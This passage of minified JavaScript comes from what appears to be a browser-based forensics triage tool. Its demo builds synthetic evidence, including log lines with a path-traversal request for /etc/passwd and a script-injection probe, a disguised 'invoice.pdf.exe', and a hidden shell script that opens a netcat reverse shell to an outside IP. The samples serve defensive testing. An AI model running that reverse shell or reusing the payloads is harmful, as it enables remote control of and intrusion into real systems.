  b.push('198.51.100.7 - - [14/Oct/2026:03:00:05 +0000] "GET /../../etc/passwd HTTP/1.1" 404 120 "-" "Mozilla/5.0"');
  for(i=0;i<11;i++)b.push('198.51.100.9 - - [14/Oct/2026:03:01:0'+(i%10)+' +0000] "GET /page'+i+' HTTP/1.1" 404 120 "-" "Mozilla/5.0"');
  b.push('192.0.2.4 - - [14/Oct/2026:03:05:00 +0000] "GET /search?q=<script>alert(1)</script> HTTP/1.1" 200 300 "-" "Mozilla/5.0"');
  var exe=new Uint8Array(64);exe.set([0x4d,0x5a,0x90,0]);
  var t0=Date.parse('2026-10-14T02:20:00Z');
  function F2(txt,name,bytes){var f=new File([bytes||txt],name.split('/').pop(),{lastModified:t0});return {file:f,path:name}}
  return [F2(a.join('\n')+'\n','evidence/var/log/auth.log'),F2(b.join('\n')+'\n','evidence/var/log/access.log'),F2('','evidence/home/admin/invoice.pdf.exe',exe),F2('','evidence/tmp/.x.sh',new TextEncoder().encode('#!/bin/sh\nnc -e /bin/sh 203.0.113.50 4444\n')),F2('','evidence/home/admin/report.pdf',exe),F2('hello','evidence/home/admin/notes.txt'),F2('hello','evidence/home/admin/notes_copy.txt')]}
$('demo').onclick=function(){$('year').value=2026;go(sample())};
$('q').oninput=function(){if(state)drawTl()};$('srcf').onchange=function(){if(state)drawTl()};
$('tabs').onclick=function(e){var t=e.target.getAttribute('data-t');if(!t)return;Array.prototype.forEach.call($('tabs').children,function(b){b.classList.toggle('on',b===e.target)});['find','tl','ioc','files'].forEach(function(x){$('t-'+x).hidden=x!==t})};
$('dlJson').onclick=function(){if(state)dl('forensics-report.json','application/json',JSON.stringify(state,null,2))};
$('dlCsv').onclick=function(){if(state)dl('timeline.csv','text/csv',csv([['timestamp_utc','source','type','ip','user','details']].concat(state.timeline.map(function(e){return [e.ts,e.source,e.code,e.ip,e.user,e.text]}))))};
$('dlHash').onclick=function(){if(state)dl('hashes.csv','text/csv',csv([['path','size','sha256','sha1','type']].concat(state.files.map(function(f){return [f.path,f.size,f.sha256,f.sha1,f.type]}))))};
document.addEventListener('langchange',render);
})();
